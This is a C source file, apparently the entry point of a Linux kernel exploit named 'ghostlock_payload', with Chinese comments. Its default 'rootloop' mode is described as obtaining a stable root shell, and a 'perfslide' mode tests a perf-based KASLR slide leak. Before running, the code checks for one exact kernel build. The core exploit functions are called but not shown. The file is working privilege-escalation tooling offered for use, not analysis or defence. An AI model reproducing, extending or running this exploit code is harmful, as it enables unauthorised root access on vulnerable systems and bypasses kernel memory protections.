/* SPDX-License-Identifier: AGPL-3.0-only */
/* entry.c (slim) — 仅保留最终可用路径
 * 用法：
 *   ghostlock_payload rootloop  [logdir]   # 获取稳定 root shell（默认）
 *   ghostlock_payload perfslide [logdir]   # 仅检查 perf KASLR slide 是否可用
 */
#include "common.h"
#include <sys/utsname.h>
#include <stdarg.h>

static int g_log_fd = -1;

void disklog_write(const char *fmt, ...) {
  if (g_log_fd < 0) return;
  char buf[2048];
  va_list ap;
  va_start(ap, fmt);
  int n = vsnprintf(buf, sizeof(buf) - 1, fmt, ap);
  va_end(ap);
  if (n < 0) return;
  if (n > (int)sizeof(buf) - 2) n = (int)sizeof(buf) - 2;
  buf[n++] = '\n';
  ssize_t w = write(g_log_fd, buf, (size_t)n);
  (void)w;
  fsync(g_log_fd);
}

static void log_open(const char *dir) {
  if (!dir || !dir[0]) return;
  char path[512];
  snprintf(path, sizeof(path), "%s/payload.log", dir);
  g_log_fd = open(path, O_WRONLY | O_CREAT | O_APPEND | O_SYNC | O_CLOEXEC, 0644);
}

static int guard_kernel(void) {
  struct utsname u;
  if (uname(&u) != 0) { pr_error("guard: uname failed errno=%d\n", errno); return 0; }
  pr_info("guard: uname %s %s %s\n", u.sysname, u.release, u.version);
  if (strcmp(u.release, GUARD_KERNEL_RELEASE) != 0) {
    pr_error("guard: release mismatch want=%s got=%s\n", GUARD_KERNEL_RELEASE, u.release);
    return 0;
  }
  if (!strstr(u.version, "Fri Aug 15 12:00:23 CST 2025")) {
    pr_error("guard: build string mismatch\n");
    return 0;
  }
  int fd = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
  if (fd < 0) { pr_error("guard: boot_id unreadable errno=%d\n", errno); return 0; }
  close(fd);
  pr_success("guard: ok\n");
  return 1;
}

int main(int argc, char **argv) {
  setvbuf(stdout, NULL, _IONBF, 0);
  setvbuf(stderr, NULL, _IONBF, 0);
  set_unbuffer();
  if (argc > 2) log_open(argv[2]);
  log_startup_context();
  const char *mode = (argc > 1) ? argv[1] : "rootloop";
  pr_success("payload start pid=%d uid=%d mode=%s\n", getpid(), getuid(), mode);
  if (!guard_kernel()) { pr_error("guard failed; refusing to run\n"); return 2; }
  if (strcmp(mode, "rootloop") == 0) return rootloop_run();
  if (strcmp(mode, "perfslide") == 0) {
    uintptr_t s = 0;
    int r = perf_slide_run(&s);
    pr_success("perfslide: ret=%d slide=%016zx\n", r, s);
    return r == 0 ? 0 : 1;
  }
  pr_error("usage: %s [rootloop|perfslide] [logdir]\n", argv[0]);
  return 2;
}
